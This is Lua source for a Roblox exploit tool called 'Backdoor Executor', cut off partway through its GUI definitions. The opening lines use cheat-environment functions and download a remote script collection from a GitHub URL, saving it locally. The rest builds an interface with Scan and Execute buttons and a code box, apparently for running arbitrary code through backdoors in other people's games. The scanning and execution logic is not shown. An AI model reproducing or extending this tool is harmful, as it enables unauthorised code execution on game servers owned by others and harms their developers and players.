local StarterGui = cloneref(game:GetService("StarterGui"))

function notify(message)
	StarterGui:SetCore("SendNotification", {
		Title = "Backdoor Executor",
		Text = tostring(message),
		Duration = 5
	})
end

local env = getgenv()
if env.BackdoorExecutor then notify('Backdoor Executor already running!') return end

local BackdoorExecutor_Folder = "BackdoorExecutor"
local Scripts_Folder = "BackdoorExecutor/Scripts"
local Scripts_File = Scripts_Folder .. "/Scripts.luau"

local Scripts_File_Url = game:HttpGet("https://raw.githubusercontent.com/adm400ba/Backdoor-Executor/refs/heads/main/Scripts/Scripts.luau")

if not isfolder(BackdoorExecutor_Folder) then
makefolder(BackdoorExecutor_Folder)
end

if not isfolder(Scripts_Folder) then
makefolder(Scripts_Folder)
end

writefile(Scripts_File, Scripts_File_Url)

-- Gui2Lua source reconstruction

-- Instances: 76 | Scripts: 6 | Modules: 0 | Tags: 0
-- StarterGui.ScreenGui
local ScreenGui = Instance.new("ScreenGui");
-- StarterGui.ScreenGui.Frame
local Frame = Instance.new("Frame");
-- StarterGui.ScreenGui.Frame.UICorner
local UICorner = Instance.new("UICorner");
-- StarterGui.ScreenGui.Frame.TextLabel
local TextLabel = Instance.new("TextLabel");
-- StarterGui.ScreenGui.Frame.LocalScript
local LocalScript = Instance.new("LocalScript");
-- StarterGui.ScreenGui.Frame.ScanButton
local ScanButton = Instance.new("TextButton");
-- StarterGui.ScreenGui.Frame.ScanButton.UICorner
local UICorner2 = Instance.new("UICorner");
-- StarterGui.ScreenGui.Frame.ScanButton.UIStroke
local UIStroke = Instance.new("UIStroke");
-- StarterGui.ScreenGui.Frame.ScanButton.ImageLabel
local ImageLabel = Instance.new("ImageLabel");
-- StarterGui.ScreenGui.Frame.Tab1
local Tab1 = Instance.new("Frame");
-- StarterGui.ScreenGui.Frame.Tab1.TextBox
local TextBox = Instance.new("TextBox");
-- StarterGui.ScreenGui.Frame.Tab1.TextBox.UICorner
local UICorner3 = Instance.new("UICorner");
-- StarterGui.ScreenGui.Frame.Tab1.TextBox.UIStroke
local UIStroke2 = Instance.new("UIStroke");
-- StarterGui.ScreenGui.Frame.Tab1.ExecuteButton
local ExecuteButton = Instance.new("ImageButton");
-- StarterGui.ScreenGui.Frame.Tab1.ExecuteButton.UICorner
local UICorner4 = Instance.new("UICorner");
-- StarterGui.ScreenGui.Frame.Tab1.ExecuteButton.UIStroke
local UIStroke3 = Instance.new("UIStroke");
-- StarterGui.ScreenGui.Frame.Tab1.ClearButton
local ClearButton = Instance.new("ImageButton");
-- StarterGui.ScreenGui.Frame.Tab1.ClearButton.LocalScript
local LocalScript2 = Instance.new("LocalScript");
-- StarterGui.ScreenGui.Frame.Tab1.ClearButton.UICorner
local UICorner5 = Instance.new("UICorner");
-- StarterGui.ScreenGui.Frame.Tab1.ClearButton.UIStroke
local UIStroke4 = Instance.new("UIStroke");
-- StarterGui.ScreenGui.Frame.Tab1.R6Button
local R6Button = Instance.new("TextButton");
-- StarterGui.ScreenGui.Frame.Tab1.R6Button.UICorner
local UICorner6 = Instance.new("UICorner");
-- StarterGui.ScreenGui.Frame.Tab1.R6Button.UIStroke
local UIStroke5 = Instance.new("UIStroke");
-- StarterGui.ScreenGui.Frame.Tab1.RespawnButton
local RespawnButton = Instance.new("TextButton");
-- StarterGui.ScreenGui.Frame.Tab1.RespawnButton.UICorner
local UICorner7 = Instance.new("UICorner");
-- StarterGui.ScreenGui.Frame.Tab1.RespawnButton.UIStroke
local UIStroke6 = Instance.new("UIStroke");
-- StarterGui.ScreenGui.Frame.Tab1Button
local Tab1Button = Instance.new("ImageButton");
-- StarterGui.ScreenGui.Frame.Tab2Button
local Tab2Button = Instance.new("ImageButton");
-- StarterGui.ScreenGui.Frame.Tab2
local Tab2 = Instance.new("Frame");
-- StarterGui.ScreenGui.Frame.Tab2.TextBox
local TextBox2 = Instance.new("TextBox");
-- StarterGui.ScreenGui.Frame.Tab2.TextBox.UICorner
local UICorner8 = Instance.new("UICorner");
-- StarterGui.ScreenGui.Frame.Tab2.TextBox.UIStroke
local UIStroke7 = Instance.new("UIStroke");
-- StarterGui.ScreenGui.Frame.Tab2.TextBox.ImageLabel
local ImageLabel2 = Instance.new("ImageLabel");
-- StarterGui.ScreenGui.Frame.Tab2.ScrollingFrame
local ScrollingFrame = Instance.new("ScrollingFrame");
-- StarterGui.ScreenGui.Frame.Tab2.ScrollingFrame.ExampleScript
local ExampleScript = Instance.new("Frame");
-- StarterGui.ScreenGui.Frame.Tab2.ScrollingFrame.ExampleScript.UICorner
local UICorner9 = Instance.new("UICorner");
-- StarterGui.ScreenGui.Frame.Tab2.ScrollingFrame.ExampleScript.UIStroke
local UIStroke8 = Instance.new("UIStroke");
-- StarterGui.ScreenGui.Frame.Tab2.ScrollingFrame.ExampleScript.ScriptName
local ScriptName = Instance.new("TextLabel");
-- StarterGui.ScreenGui.Frame.Tab2.ScrollingFrame.ExampleScript.UIPadding
local UIPadding = Instance.new("UIPadding");
-- StarterGui.ScreenGui.Frame.Tab2.ScrollingFrame.ExampleScript.Buttons
local Buttons = Instance.new("Frame");
-- StarterGui.ScreenGui.Frame.Tab2.ScrollingFrame.ExampleScript.Buttons.ExecuteScript
local ExecuteScript = Instance.new("TextButton");
-- StarterGui.ScreenGui.Frame.Tab2.ScrollingFrame.ExampleScript.Buttons.ExecuteScript.UICorner
local UICorner10 = Instance.new("UICorner");
-- StarterGui.ScreenGui.Frame.Tab2.ScrollingFrame.ExampleScript.Buttons.ExecuteScript.UIStroke
local UIStroke9 = Instance.new("UIStroke");
-- StarterGui.ScreenGui.Frame.Tab2.ScrollingFrame.ExampleScript.Buttons.OpenInEditor
local OpenInEditor = Instance.new("TextButton");
-- StarterGui.ScreenGui.Frame.Tab2.ScrollingFrame.ExampleScript.Buttons.OpenInEditor.UICorner
local UICorner11 = Instance.new("UICorner");
-- StarterGui.ScreenGui.Frame.Tab2.ScrollingFrame.ExampleScript.Buttons.OpenInEditor.UIStroke
local UIStroke10 = Instance.new("UIStroke");
-- StarterGui.ScreenGui.Frame.Tab2.ScrollingFrame.ExampleScript.UIListLayout
local UIListLayout = Instance.new("UIListLayout");
-- StarterGui.ScreenGui.Frame.Tab2.ScrollingFrame.ExampleScript.ScriptDescription
local ScriptDescription = Instance.new("TextLabel");
-- StarterGui.ScreenGui.Frame.Tab2.ScrollingFrame.ExampleScript.Divider
local Divider = Instance.new("Frame");
-- StarterGui.ScreenGui.Frame.Tab2.ScrollingFrame.UIListLayout
local UIListLayout2 = Instance.new("UIListLayout");
-- StarterGui.ScreenGui.Frame.Tab2.ScrollingFrame.UIPadding
local UIPadding2 = Instance.new("UIPadding");
-- StarterGui.ScreenGui.Frame.Tab2.NoResultsFound
local NoResultsFound = Instance.new("TextLabel");
-- StarterGui.ScreenGui.Frame.Indicator
local Indicator = Instance.new("Frame");
-- StarterGui.ScreenGui.Frame.Indicator.UICorner
local UICorner12 = Instance.new("UICorner");
-- StarterGui.ScreenGui.Frame.CloseButton
local CloseButton = Instance.new("ImageButton");
-- StarterGui.ScreenGui.Frame.CloseButton.LocalScript
local LocalScript3 = Instance.new("LocalScript");
-- StarterGui.ScreenGui.Frame.Tab3Button
local Tab3Button = Instance.new("ImageButton");
-- StarterGui.ScreenGui.Frame.Tab3
local Tab3 = Instance.new("Frame");
-- StarterGui.ScreenGui.Frame.Tab3.Status
local Status = Instance.new("Frame");
-- StarterGui.ScreenGui.Frame.Tab3.Status.UICorner
local UICorner13 = Instance.new("UICorner");
-- StarterGui.ScreenGui.Frame.Tab3.Status.UIStroke
local UIStroke11 = Instance.new("UIStroke");
-- StarterGui.ScreenGui.Frame.Tab3.Status.TextLabel
local TextLabel2 = Instance.new("TextLabel");
-- StarterGui.ScreenGui.Frame.Tab3.Status.StatusCircle
local StatusCircle = Instance.new("Frame");
-- StarterGui.ScreenGui.Frame.Tab3.Status.StatusCircle.UICorner
local UICorner14 = Instance.new("UICorner");
-- StarterGui.ScreenGui.Frame.Tab3.Status.StatusCircle.StatusText
local StatusText = Instance.new("TextLabel");
-- StarterGui.ScreenGui.Frame.Tab3.OpenConsole
local OpenConsole = Instance.new("TextButton");
-- StarterGui.ScreenGui.Frame.Tab3.OpenConsole.UICorner
local UICorner15 = Instance.new("UICorner");
-- StarterGui.ScreenGui.Frame.Tab3.OpenConsole.UIStroke
local UIStroke12 = Instance.new("UIStroke");
-- StarterGui.ScreenGui.Frame.Tab3.OpenConsole.LocalScript
local LocalScript4 = Instance.new("LocalScript");
-- StarterGui.ScreenGui.Frame.Tab3.OpenConsole.ImageLabel
local ImageLabel3 = Instance.new("ImageLabel");
-- StarterGui.ScreenGui.MinimizeButton
local MinimizeButton = Instance.new("ImageButton");
-- StarterGui.ScreenGui.MinimizeButton.UICorner
local UICorner16 = Instance.new("UICorner");
-- StarterGui.ScreenGui.MinimizeButton.UIStroke
local UIStroke13 = Instance.new("UIStroke");
-- StarterGui.ScreenGui.MinimizeButton.LocalScript
local LocalScript5 = Instance.new("LocalScript");
-- StarterGui.ScreenGui.MinimizeButton.LocalScript
local LocalScript6 = Instance.new("LocalScript");
-- StarterGui.ScreenGui.UIScale
local UIScale = Instance.new("UIScale");
ScreenGui["ResetOnSpawn"] = false;
ScreenGui["ZIndexBehavior"] = Enum.ZIndexBehavior.Sibling;
Frame["Active"] = true;
Frame["AnchorPoint"] = Vector2.new(0.5, 0.5);
Frame["BackgroundColor3"] = Color3.new(0.078431375324726105, 0.078431375324726105, 0.078431375324726105);
Frame["BorderColor3"] = Color3.new(0, 0, 0);
Frame["BorderSizePixel"] = 15;
Frame["Position"] = UDim2.new(0.51490002870559692, 0, 0.51349997520446777, 0);
Frame["Size"] = UDim2.new(0, 464, 0, 276);
UICorner["BottomLeftRadius"] = UDim.new(0, 20);
UICorner["BottomRightRadius"] = UDim.new(0, 20);
UICorner["TopLeftRadius"] = UDim.new(0, 20);
UICorner["TopRightRadius"] = UDim.new(0, 20);
TextLabel["BackgroundColor3"] = Color3.new(1, 1, 1);
TextLabel["BackgroundTransparency"] = 1;
TextLabel["BorderColor3"] = Color3.new(0, 0, 0);
TextLabel["BorderSizePixel"] = 0;
TextLabel["FontFace"] = Font.new("rbxasset://fonts/families/Montserrat.json", Enum.FontWeight.Regular, Enum.FontStyle.Normal);
TextLabel["Position"] = UDim2.new(0, 8, 0, -2);
TextLabel["Size"] = UDim2.new(0, 197, 0, 50);
TextLabel["Text"] = "Backdoor Executor v0.1.0";
TextLabel["TextColor3"] = Color3.new(1, 1, 1);
TextLabel["TextSize"] = 18;
ScanButton["BackgroundColor3"] = Color3.new(0.11764705926179886, 0.11764705926179886, 0.11764705926179886);
ScanButton["BorderColor3"] = Color3.new(0, 0, 0);
ScanButton["BorderSizePixel"] = 0;
ScanButton["FontFace"] = Font.new("rbxasset://fonts/families/BuilderSans.json", Enum.FontWeight.Regular, Enum.FontStyle.Normal);
ScanButton["Name"] = "ScanButton";
ScanButton["Position"] = UDim2.new(0, 303, 0, 11);
ScanButton["Size"] = UDim2.new(0, 105, 0, 28);
ScanButton["Text"] = "Scan";
ScanButton["TextColor3"] = Color3.new(1, 1, 1);
ScanButton["TextSize"] = 14;
UICorner2["BottomLeftRadius"] = UDim.new(0, 20);
UICorner2["BottomRightRadius"] = UDim.new(0, 20);
UICorner2["TopLeftRadius"] = UDim.new(0, 20);
UICorner2["TopRightRadius"] = UDim.new(0, 20);
UIStroke["ApplyStrokeMode"] = Enum.ApplyStrokeMode.Border;
UIStroke["Color"] = Color3.new(1, 1, 1);
ImageLabel["BackgroundColor3"] = Color3.new(1, 1, 1);
ImageLabel["BackgroundTransparency"] = 1;
ImageLabel["BorderColor3"] = Color3.new(0, 0, 0);
ImageLabel["BorderSizePixel"] = 0;
ImageLabel["Image"] = "rbxassetid://126544908146540";
ImageLabel["ImageContent"] = Content.fromUri("rbxassetid://126544908146540");
ImageLabel["Position"] = UDim2.new(0, 7, 0, 0);
ImageLabel["Size"] = UDim2.new(0, 29, 0, 28);
Tab1["BackgroundColor3"] = Color3.new(1, 1, 1);
Tab1["BackgroundTransparency"] = 1;
Tab1["BorderColor3"] = Color3.new(0, 0, 0);
Tab1["BorderSizePixel"] = 0;
Tab1["Name"] = "Tab1";
Tab1["Position"] = UDim2.new(0, 58, 0, 50);
Tab1["Size"] = UDim2.new(0, 392, 0, 211);
Tab1["Visible"] = false;
TextBox["BackgroundColor3"] = Color3.new(0.11764705926179886, 0.11764705926179886, 0.11764705926179886);
TextBox["BorderColor3"] = Color3.new(0, 0, 0);
TextBox["BorderSizePixel"] = 0;
TextBox["ClearTextOnFocus"] = false;
TextBox["FontFace"] = Font.new("rbxasset://fonts/families/BuilderMono.json", Enum.FontWeight.Regular, Enum.FontStyle.Normal);
TextBox["PlaceholderText"] = "print(\"code\")";
TextBox["Size"] = UDim2.new(0, 392, 0, 166);
TextBox["Text"] = "";
TextBox["TextColor3"] = Color3.new(1, 1, 1);
TextBox["TextSize"] = 19;
TextBox["TextWrapped"] = true;
TextBox["TextXAlignment"] = Enum.TextXAlignment.Left;
TextBox["TextYAlignment"] = Enum.TextYAlignment.Top;
UICorner3["BottomLeftRadius"] = UDim.new(0, 20);
UICorner3["BottomRightRadius"] = UDim.new(0, 20);
UICorner3["TopLeftRadius"] = UDim.new(0, 20);
UICorner3["TopRightRadius"] = UDim.new(0, 20);
UIStroke2["ApplyStrokeMode"] = Enum.ApplyStrokeMode.Border;
UIStroke2["Color"] = Color3.new(1, 1, 1);
ExecuteButton["BackgroundColor3"] = Color3.new(0.11764705926179886, 0.11764705926179886, 0.11764705926179886);
ExecuteButton["BorderColor3"] = Color3.new(0, 0, 0);
ExecuteButton["BorderSizePixel"] = 0;
ExecuteButton["Image"] = "rbxassetid://135609604299893";
ExecuteButton["ImageContent"] = Content.fromUri("rbxassetid://135609604299893");
ExecuteButton["Name"] = "ExecuteButton";
ExecuteButton["Position"] = UDim2.new(0, 0, 0, 173);
ExecuteButton["Size"] = UDim2.new(0, 40, 0, 40);
UICorner4["BottomLeftRadius"] = UDim.new(0, 20);
UICorner4["BottomRightRadius"] = UDim.new(0, 20);
UICorner4["TopLeftRadius"] = UDim.new(0, 20);
UICorner4["TopRightRadius"] = UDim.new(0, 20);
UIStroke3["ApplyStrokeMode"] = Enum.ApplyStrokeMode.Border;
UIStroke3["Color"] = Color3.new(1, 1, 1);
ClearButton["BackgroundColor3"] = Color3.new(0.11764705926179886, 0.11764705926179886, 0.11764705926179886);
ClearButton["BorderColor3"] = Color3.new(0, 0, 0);
ClearButton["BorderSizePixel"] = 0;
ClearButton["Image"] = "rbxassetid://133957773112410";
ClearButton["ImageContent"] = Content.fromUri("rbxassetid://133957773112410");
ClearButton["Name"] = "ClearButton";
ClearButton["Position"] = UDim2.new(0, 46, 0, 173);
ClearButton["Size"] = UDim2.new(0, 40, 0, 40);
UICorner5["BottomLeftRadius"] = UDim.new(0, 20);
UICorner5["BottomRightRadius"] = UDim.new(0, 20);
UICorner5["TopLeftRadius"] = UDim.new(0, 20);
UICorner5["TopRightRadius"] = UDim.new(0, 20);
UIStroke4["ApplyStrokeMode"] = Enum.ApplyStrokeMode.Border;
UIStroke4["Color"] = Color3.new(1, 1, 1);
R6Button["BackgroundColor3"] = Color3.new(0.11764705926179886, 0.11764705926179886, 0.11764705926179886);
R6Button["BorderColor3"] = Color3.new(0, 0, 0);
R6Button["BorderSizePixel"] = 0;
R6Button["FontFace"] = Font.new("rbxasset://fonts/families/BuilderSans.json", Enum.FontWeight.Regular, Enum.FontStyle.Normal);
R6Button["Name"] = "R6Button";
R6Button["Position"] = UDim2.new(0, 92, 0, 173);
R6Button["Size"] = UDim2.new(0, 104, 0, 40);
R6Button["Text"] = "R6";
R6Button["TextColor3"] = Color3.new(1, 1, 1);
R6Button["TextSize"] = 30;
UICorner6["BottomLeftRadius"] = UDim.new(0, 20);
UICorner6["BottomRightRadius"] = UDim.new(0, 20);
UICorner6["TopLeftRadius"] = UDim.new(0, 20);
UICorner6["TopRightRadius"] = UDim.new(0, 20);
UIStroke5["ApplyStrokeMode"] = Enum.ApplyStrokeMode.Border;
UIStroke5["Color"] = Color3.new(1, 1, 1);
RespawnButton["BackgroundColor3"] = Color3.new(0.11764705926179886, 0.11764705926179886, 0.11764705926179886);
RespawnButton["BorderColor3"] = Color3.new(0, 0, 0);
RespawnButton["BorderSizePixel"] = 0;
RespawnButton["FontFace"] = Font.new("rbxasset://fonts/families/BuilderSans.json", Enum.FontWeight.Regular, Enum.FontStyle.Normal);
RespawnButton["Name"] = "RespawnButton";
RespawnButton["Position"] = UDim2.new(0, 204, 0, 173);
RespawnButton["Size"] = UDim2.new(0, 188, 0, 40);
RespawnButton["Text"] = "Respawn";
RespawnButton["TextColor3"] = Color3.new(1, 1, 1);
RespawnButton["TextSize"] = 30;
UICorner7["BottomLeftRadius"] = UDim.new(0, 20);
UICorner7["BottomRightRadius"] = UDim.new(0, 20);
UICorner7["TopLeftRadius"] = UDim.new(0, 20);
UICorner7["TopRightRadius"] = UDim.new(0, 20);
UIStroke6["ApplyStrokeMode"] = Enum.ApplyStrokeMode.Border;
UIStroke6["Color"] = Color3.new(1, 1, 1);
Tab1Button["AutoButtonColor"] = false;
Tab1Button["BackgroundColor3"] = Color3.new(1, 1, 1);
Tab1Button["BackgroundTransparency"] = 1;
Tab1Button["BorderColor3"] = Color3.new(0, 0, 0);
Tab1Button["BorderSizePixel"] = 0;
Tab1Button["Image"] = "rbxassetid://98755624629571";
Tab1Button["ImageContent"] = Content.fromUri("rbxassetid://98755624629571");
Tab1Button["Name"] = "Tab1Button";
Tab1Button["Position"] = UDim2.new(0, 8, 0, 50);
Tab1Button["Size"] = UDim2.new(0, 43, 0, 43);
Tab2Button["AutoButtonColor"] = false;
Tab2Button["BackgroundColor3"] = Color3.new(1, 1, 1);
Tab2Button["BackgroundTransparency"] = 1;
Tab2Button["BorderColor3"] = Color3.new(0, 0, 0);
Tab2Button["BorderSizePixel"] = 0;
Tab2Button["Image"] = "rbxassetid://123479530460544";
Tab2Button["ImageContent"] = Content.fromUri("rbxassetid://123479530460544");
Tab2Button["Name"] = "Tab2Button";
Tab2Button["Position"] = UDim2.new(0, 8, 0, 100);
Tab2Button["Size"] = UDim2.new(0, 43, 0, 43);
Tab2["BackgroundColor3"] = Color3.new(1, 1, 1);
Tab2["BackgroundTransparency"] = 1;
Tab2["BorderColor3"] = Color3.new(0, 0, 0);
Tab2["BorderSizePixel"] = 0;
Tab2["Name"] = "Tab2";
Tab2["Position"] = UDim2.new(0, 58, 0, 50);
Tab2["Size"] = UDim2.new(0, 392, 0, 211);
Tab2["Visible"] = false;
TextBox2["BackgroundColor3"] = Color3.new(0.11764705926179886, 0.11764705926179886, 0.11764705926179886);
TextBox2["BorderColor3"] = Color3.new(0, 0, 0);
TextBox2["BorderSizePixel"] = 0;
TextBox2["ClearTextOnFocus"] = false;
TextBox2["ClipsDescendants"] = true;
TextBox2["FontFace"] = Font.new("rbxasset://fonts/families/BuilderSans.json", Enum.FontWeight.Regular, Enum.FontStyle.Normal);
TextBox2["PlaceholderText"] = "Search...";
TextBox2["Size"] = UDim2.new(0, 392, 0, 33);
TextBox2["Text"] = "";
TextBox2["TextColor3"] = Color3.new(1, 1, 1);
TextBox2["TextSize"] = 30;
UICorner8["BottomLeftRadius"] = UDim.new(0, 20);
UICorner8["BottomRightRadius"] = UDim.new(0, 20);
UICorner8["TopLeftRadius"] = UDim.new(0, 20);
UICorner8["TopRightRadius"] = UDim.new(0, 20);
UIStroke7["ApplyStrokeMode"] = Enum.ApplyStrokeMode.Border;
UIStroke7["Color"] = Color3.new(1, 1, 1);
ImageLabel2["BackgroundColor3"] = Color3.new(1, 1, 1);
ImageLabel2["BackgroundTransparency"] = 1;
ImageLabel2["BorderColor3"] = Color3.new(0, 0, 0);
ImageLabel2["BorderSizePixel"] = 0;
ImageLabel2["Image"] = "rbxassetid://121018724060431";
ImageLabel2["ImageContent"] = Content.fromUri("rbxassetid://121018724060431");
ImageLabel2["Position"] = UDim2.new(0, 2, 0, 0);
ImageLabel2["Size"] = UDim2.new(0, 33, 0, 33);
ScrollingFrame["Active"] = true;
ScrollingFrame["AutoLocalize"] = false;
ScrollingFrame["AutomaticCanvasSize"] = Enum.AutomaticSize.Y;
ScrollingFrame["BackgroundColor3"] = Color3.new(1, 1, 1);
ScrollingFrame["BackgroundTransparency"] = 1;
ScrollingFrame["BorderColor3"] = Color3.new(0, 0, 0);
ScrollingFrame["BorderSizePixel"] = 0;
ScrollingFrame["CanvasSize"] = UDim2.new(0, 0, 0, 0);
ScrollingFrame["Position"] = UDim2.new(0, 0, 0, 40);
ScrollingFrame["ScrollBarImageColor3"] = Color3.new(0, 0, 0);
ScrollingFrame["ScrollBarImageTransparency"] = 1;
ScrollingFrame["ScrollBarThickness"] = 0;
ScrollingFrame["ScrollingDirection"] = Enum.ScrollingDirection.Y;
ScrollingFrame["Size"] = UDim2.new(0, 392, 0, 171);
ExampleScript["AutomaticSize"] = Enum.AutomaticSize.Y;
ExampleScript["BackgroundColor3"] = Color3.new(0.11764705926179886, 0.11764705926179886, 0.11764705926179886);
ExampleScript["BorderColor3"] = Color3.new(0, 0, 0);
ExampleScript["BorderSizePixel"] = 0;
ExampleScript["Name"] = "ExampleScript";
ExampleScript["Position"] = UDim2.new(0, 7, 0, 5);
ExampleScript["Size"] = UDim2.new(0, 379, 0, 80);
ExampleScript["Visible"] = false;
UICorner9["BottomLeftRadius"] = UDim.new(0, 20);
UICorner9["BottomRightRadius"] = UDim.new(0, 20);
UICorner9["TopLeftRadius"] = UDim.new(0, 20);
UICorner9["TopRightRadius"] = UDim.new(0, 20);
UIStroke8["ApplyStrokeMode"] = Enum.ApplyStrokeMode.Border;
UIStroke8["Color"] = Color3.new(1, 1, 1);
ScriptName["AutoLocalize"] = false;
ScriptName["AutomaticSize"] = Enum.AutomaticSize.Y;
ScriptName["BackgroundColor3"] = Color3.new(1, 1, 1);
ScriptName["BackgroundTransparency"] = 1;
ScriptName["BorderColor3"] = Color3.new(0, 0, 0);
ScriptName["BorderSizePixel"] = 0;
ScriptName["ClipsDescendants"] = true;
ScriptName["FontFace"] = Font.new("rbxasset://fonts/families/Montserrat.json", Enum.FontWeight.Regular, Enum.FontStyle.Normal);
ScriptName["Name"] = "ScriptName";
ScriptName["Position"] = UDim2.new(0, 17, 0, 0);
ScriptName["RichText"] = true;
ScriptName["Size"] = UDim2.new(0, 350, 0, 24);
ScriptName["Text"] = "";
ScriptName["TextColor3"] = Color3.new(1, 1, 1);
ScriptName["TextSize"] = 30;
ScriptName["TextWrapped"] = true;
ScriptName["TextXAlignment"] = Enum.TextXAlignment.Left;
UIPadding["PaddingBottom"] = UDim.new(0, 12);
UIPadding["PaddingTop"] = UDim.new(0, 4);
Buttons["BackgroundColor3"] = Color3.new(1, 1, 1);
Buttons["BackgroundTransparency"] = 1;
Buttons["BorderColor3"] = Color3.new(0, 0, 0);
Buttons["BorderSizePixel"] = 0;
Buttons["LayoutOrder"] = 4;
Buttons["Name"] = "Buttons";
Buttons["Position"] = UDim2.new(0, 10, 0, 31);
Buttons["Size"] = UDim2.new(0, 346, 0, 40);
ExecuteScript["BackgroundColor3"] = Color3.new(0.11764705926179886, 0.11764705926179886, 0.11764705926179886);
ExecuteScript["BorderColor3"] = Color3.new(0, 0, 0);
ExecuteScript["BorderSizePixel"] = 0;
ExecuteScript["FontFace"] = Font.new("rbxasset://fonts/families/BuilderSans.json", Enum.FontWeight.Regular, Enum.FontStyle.Normal);
ExecuteScript["LayoutOrder"] = 1;
ExecuteScript["Name"] = "ExecuteScript";
ExecuteScript["Position"] = UDim2.new(0, 0, 0, 2);
ExecuteScript["Size"] = UDim2.new(0, 166, 0, 38);
ExecuteScript["Text"] = "Execute";
ExecuteScript["TextColor3"] = Color3.new(1, 1, 1);
ExecuteScript["TextSize"] = 20;
UICorner10["BottomLeftRadius"] = UDim.new(0, 20);
UICorner10["BottomRightRadius"] = UDim.new(0, 20);
UICorner10["TopLeftRadius"] = UDim.new(0, 20);
UICorner10["TopRightRadius"] = UDim.new(0, 20);
UIStroke9["ApplyStrokeMode"] = Enum.ApplyStrokeMode.Border;
UIStroke9["Color"] = Color3.new(1, 1, 1);
OpenInEditor["BackgroundColor3"] = Color3.new(0.11764705926179886, 0.11764705926179886, 0.11764705926179886);
OpenInEditor["BorderColor3"] = Color3.new(0, 0, 0);
OpenInEditor["BorderSizePixel"] = 0;
OpenInEditor["FontFace"] = Font.new("rbxasset://fonts/families/BuilderSans.json", Enum.FontWeight.Regular, Enum.FontStyle.Normal);
OpenInEditor["LayoutOrder"] = 2;
OpenInEditor["Name"] = "OpenInEditor";
OpenInEditor["Position"] = UDim2.new(0, 180, 0, 2);
OpenInEditor["Size"] = UDim2.new(0, 166, 0, 38);
OpenInEditor["Text"] = "Open in editor";
OpenInEditor["TextColor3"] = Color3.new(1, 1, 1);
OpenInEditor["TextSize"] = 20;
UICorner11["BottomLeftRadius"] = UDim.new(0, 20);
UICorner11["BottomRightRadius"] = UDim.new(0, 20);
UICorner11["TopLeftRadius"] = UDim.new(0, 20);
UICorner11["TopRightRadius"] = UDim.new(0, 20);
UIStroke10["ApplyStrokeMode"] = Enum.ApplyStrokeMode.Border;
UIStroke10["Color"] = Color3.new(1, 1, 1);
UIListLayout["HorizontalAlignment"] = Enum.HorizontalAlignment.Center;
UIListLayout["Padding"] = UDim.new(0, 2);
UIListLayout["SortOrder"] = Enum.SortOrder.LayoutOrder;
UIListLayout["Wraps"] = true;
ScriptDescription["AutoLocalize"] = false;
ScriptDescription["AutomaticSize"] = Enum.AutomaticSize.Y;
ScriptDescription["BackgroundColor3"] = Color3.new(1, 1, 1);
ScriptDescription["BackgroundTransparency"] = 1;
ScriptDescription["BorderColor3"] = Color3.new(0, 0, 0);
ScriptDescription["BorderSizePixel"] = 0;
ScriptDescription["ClipsDescendants"] = true;
ScriptDescription["FontFace"] = Font.new("rbxasset://fonts/families/BuilderSans.json", Enum.FontWeight.Regular, Enum.FontStyle.Normal);
ScriptDescription["LayoutOrder"] = 2;
ScriptDescription["Name"] = "ScriptDescription";
ScriptDescription["Position"] = UDim2.new(0, 17, 0, 0);
ScriptDescription["Size"] = UDim2.new(0, 350, 0, 1);
ScriptDescription["Text"] = "eita";
ScriptDescription["TextColor3"] = Color3.new(1, 1, 1);
ScriptDescription["TextSize"] = 20;
ScriptDescription["TextWrapped"] = true;
ScriptDescription["TextXAlignment"] = Enum.TextXAlignment.Left;
ScriptDescription["Visible"] = false;
Divider["BackgroundColor3"] = Color3.new(1, 1, 1);
Divider["BorderColor3"] = Color3.new(0, 0, 0);
Divider["BorderSizePixel"] = 0;
Divider["LayoutOrder"] = 1;
Divider["Name"] = "Divider";
Divider["Position"] = UDim2.new(0, 0, 0, -146);
Divider["Size"] = UDim2.new(0, 352, 0, 1);
Divider["Visible"] = false;
UIListLayout2["HorizontalAlignment"] = Enum.HorizontalAlignment.Center;
UIListLayout2["Padding"] = UDim.new(0, 8);
UIListLayout2["SortOrder"] = Enum.SortOrder.LayoutOrder;
UIPadding2["PaddingBottom"] = UDim.new(0, 4);
UIPadding2["PaddingTop"] = UDim.new(0, 4);
NoResultsFound["BackgroundColor3"] = Color3.new(1, 1, 1);
NoResultsFound["BackgroundTransparency"] = 1;
NoResultsFound["BorderColor3"] = Color3.new(0, 0, 0);
NoResultsFound["BorderSizePixel"] = 0;
NoResultsFound["FontFace"] = Font.new("rbxasset://fonts/families/BuilderSans.json", Enum.FontWeight.Regular, Enum.FontStyle.Normal);
NoResultsFound["Name"] = "NoResultsFound";
NoResultsFound["Position"] = UDim2.new(0, 0, 0, 40);
NoResultsFound["Size"] = UDim2.new(0, 392, 0, 171);
NoResultsFound["Text"] = "No results found.";
NoResultsFound["TextColor3"] = Color3.new(1, 1, 1);
NoResultsFound["TextSize"] = 30;
Indicator["BackgroundColor3"] = Color3.new(1, 1, 1);
Indicator["BorderColor3"] = Color3.new(0, 0, 0);
Indicator["BorderSizePixel"] = 0;
Indicator["Name"] = "Indicator";
Indicator["Position"] = UDim2.new(0, 0, 0, 50);
Indicator["Size"] = UDim2.new(0, 4, 0, 43);
CloseButton["AutoButtonColor"] = false;
CloseButton["BackgroundColor3"] = Color3.new(1, 1, 1);
CloseButton["BackgroundTransparency"] = 1;
CloseButton["BorderColor3"] = Color3.new(0, 0, 0);
CloseButton["BorderSizePixel"] = 0;
CloseButton["Image"] = "rbxassetid://110786993356448";
CloseButton["ImageContent"] = Content.fromUri("rbxassetid://110786993356448");
CloseButton["Name"] = "CloseButton";
CloseButton["Position"] = UDim2.new(0, 414, 0, 0);
CloseButton["Size"] = UDim2.new(0, 50, 0, 50);
Tab3Button["AutoButtonColor"] = false;
Tab3Button["BackgroundColor3"] = Color3.new(1, 1, 1);
Tab3Button["BackgroundTransparency"] = 1;
Tab3Button["BorderColor3"] = Color3.new(0, 0, 0);
Tab3Button["BorderSizePixel"] = 0;
Tab3Button["Image"] = "rbxassetid://124560466474914";
Tab3Button["ImageContent"] = Content.fromUri("rbxassetid://124560466474914");
Tab3Button["Name"] = "Tab3Button";
Tab3Button["Position"] = UDim2.new(0, 8, 0, 150);
Tab3Button["Size"] = UDim2.new(0, 43, 0, 43);
Tab3["BackgroundColor3"] = Color3.new(1, 1, 1);
Tab3["BackgroundTransparency"] = 1;
Tab3["BorderColor3"] = Color3.new(0, 0, 0);
Tab3["BorderSizePixel"] = 0;
Tab3["Name"] = "Tab3";
Tab3["Position"] = UDim2.new(0, 58, 0, 50);
Tab3["Size"] = UDim2.new(0, 392, 0, 211);
Tab3["Visible"] = false;
Status["Active"] = true;
